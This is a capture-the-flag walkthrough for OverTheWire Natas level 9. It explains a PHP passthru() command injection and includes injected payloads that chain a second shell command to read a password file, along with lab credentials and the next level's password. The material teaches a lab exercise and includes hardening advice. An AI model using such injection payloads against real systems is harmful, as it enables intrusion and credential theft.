---
title: "OverTheWire Natas — Level 8 → 9"
description: "A step by step tutorial for OverTheWire Natas Level 8 → 9."
pubDate: "2024-02-16"
slug: "overTheWire-Natas-Level-8-to-9"
category: "Web"
series: "natas"
seriesOrder: 9
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "command-injection"]
officialUrl: "https://overthewire.org/wargames/natas/natas9.html"
comments: true
readingTime: 4
---

## Login

URL: [http://natas9.natas.labs.overthewire.org](http://natas9.natas.labs.overthewire.org)  
Credentials: **natas9:ZE1ck82lmdGIoErlhQgWND6j2Wzz6b6t**

```bash
# Using curl (optional):
curl -u natas9:ZE1ck82lmdGIoErlhQgWND6j2Wzz6b6t http://natas9.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-8-to-9/homepage.jpg)

## Task

The page provides a dictionary **search** box. Viewing the source shows the backend shell command it runs whenever we submit a query.

## Anatomy of the shell call

From the source (`index-source.html`), simplified PHP:

```php
<?php
$key = "";
if (array_key_exists("needle", $_REQUEST)) {
  $key = $_REQUEST["needle"];
}
if ($key != "") {
  passthru("grep -i $key dictionary.txt");
}
```

Why is this so dangerous? Look closely at what `passthru()` actually does at the OS level. PHP does **not** invoke `/bin/grep` directly with a safe argument vector (`argv[]`). Instead, `passthru()` passes that concatenated string to `/bin/sh -c "..."`, which tokenizes and interprets shell syntax before any program launches:

```text
$_REQUEST["needle"] = "; cat /etc/natas_webpass/natas10"
                           |
                           v
PHP interpolates: "grep -i ; cat /etc/natas_webpass/natas10 dictionary.txt"
                           |
                           v
/bin/sh -c parses `;` as a command separator:
  [1] grep -i                              (fails on stderr, nothing printed)
  [2] cat /etc/natas_webpass/natas10 dictionary.txt  (prints password, then dict!)
```

Because `$key` sits inside an unquoted shell command string, metacharacters like `;`, `&&`, `||`, `|`, `$(...)`, backticks, and `#` break out of `grep`'s pattern argument and rewrite the shell command tree itself:

* **`grep -i` fails quietly:** Without a pattern, `grep` writes an error to `stderr` and exits with code 2. `passthru()` only forwards `stdout` to the HTTP response, so `stderr` disappears cleanly.
* **`cat` prints both files unless you comment out the tail:** With `; cat /etc/natas_webpass/natas10`, the leftover `dictionary.txt` becomes a *second filename argument* to `cat`, dumping the entire dictionary right below the password! Appending `#` (`; cat /etc/natas_webpass/natas10 #`) turns `dictionary.txt` into a shell comment so you only get the password line.
* **Why both `GET` and `POST` work here:** Notice the PHP code reads `$_REQUEST["needle"]` rather than strictly `$_GET` or `$_POST`. In PHP, `$_REQUEST` merges query-string parameters and POST form fields according to `request_order`, which is why sending `--data-urlencode` in a POST body and putting `?needle=%3B...` in the URL query bar hit the exact same vulnerable `passthru()` sink.

**Further reading:**

* <a href="https://www.php.net/manual/en/function.passthru.php" target="_blank" rel="noopener">PHP: `passthru`</a>
* <a href="https://owasp.org/www-community/attacks/Command_Injection" target="_blank" rel="noopener">OWASP: Command Injection</a>

## Solution

1. **Open the source** and confirm the `passthru("grep -i $key dictionary.txt");` line—notice there is zero sanitization or quoting around `$key`.

   ![source](/assets/images/natas/level-8-to-9/code.jpg)

2. **Inject a second command** to read the next level’s password file.

   Payload for the search box:

   ```text
   ; cat /etc/natas_webpass/natas10
   ```

   If you prefer `curl`, remember to URL-encode or use `--data-urlencode`:

   ```bash
   curl -u natas9:W0mMhUcRRnG8dcghE4qvk3JA9lGt8nDl \
     --data-urlencode 'needle=; cat /etc/natas_webpass/natas10' \
     http://natas9.natas.labs.overthewire.org/
   ```

   *(Note: OverTheWire occasionally rotates level passwords—if the static password above returns 401 for your instance, swap in your current `natas9` password `ZE1ck82lmdGIoErlhQgWND6j2Wzz6b6t` from Level 8.)*

3. **Read the output**: the page prints the file contents at the top of the search results (followed by `dictionary.txt` unless you add a trailing `#`).

   ![success](/assets/images/natas/level-8-to-9/success.jpg)

## Alternative payloads & CLI shortcuts

A few variations worth keeping in your notes when testing command injection in real apps:

* **Cleaner output with `#`:** `; cat /etc/natas_webpass/natas10 #` comments out `dictionary.txt` so the response stays tiny.
* **No `cat` needed:** Passing `-e "" /etc/natas_webpass/natas10 #` (or just `. /etc/natas_webpass/natas10 #`) abuses `grep`’s own positional file arguments without even spawning a second process—useful when `;` is filtered (a preview of what comes next in Natas 10!).
* **Seeing hidden errors:** When debugging blind commands in a lab, appending `2>&1` merges `stderr` into `stdout` so error messages show up in the HTML response.

## Password

```text
t7I5VHvpa14sJTUGV0cbEsbYfFP2dmOu
```

## Troubleshooting

* **Your browser or shell ate part of the payload?** → Raw `&` or `;` in URLs can break query parsing (`?needle=a&cat...` splits parameters). Use `--data-urlencode` with `curl`, or encode `;` as `%3B` and `#` as `%23`.
* **Only seeing blank results?** → Ensure there’s a leading `;` (or `|`) before `cat` so the shell terminates `grep` first. Without it, `grep` treats `cat` as the search pattern.
* **Still stuck?** → Try this full URL form:
  `http://natas9.natas.labs.overthewire.org/?needle=%3B%20cat%20/etc/natas_webpass/natas10`

## Hardening note: why sanitization blacklists lose

Attempting to patch `passthru()` by blocking `;` or `|` almost always fails against creative shell syntax—attackers pivot to `&&`, `$(...)`, backticks, newlines (`%0a`), or program-specific flags (argument injection). Even PHP’s `escapeshellarg()` only stops you from breaking out of shell quotes; if your input still sits right after `grep -i`, a user passing `-f /etc/passwd` or `--help` gets interpreted by `grep` itself as a CLI option rather than a search pattern.

The real fix is removing the shell interpreter from the loop:

1. **Best:** Perform the search natively in PHP (`file('dictionary.txt')` + `stripos()`) with zero OS process spawning.
2. **If an external binary is required:** Pass an explicit argument array (`proc_open(['grep', '-i', '--', $key, 'dictionary.txt'], ...)` in PHP 7.4+, or `subprocess.run(..., shell=False)` in Python) so `/bin/sh` never parses user input, and keep `--` before `$key` so inputs starting with `-` are never treated as `grep` flags.

---

**Boom 🎉** You just exploited a classic command injection to steal the next level’s password. On to **natas10**!

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
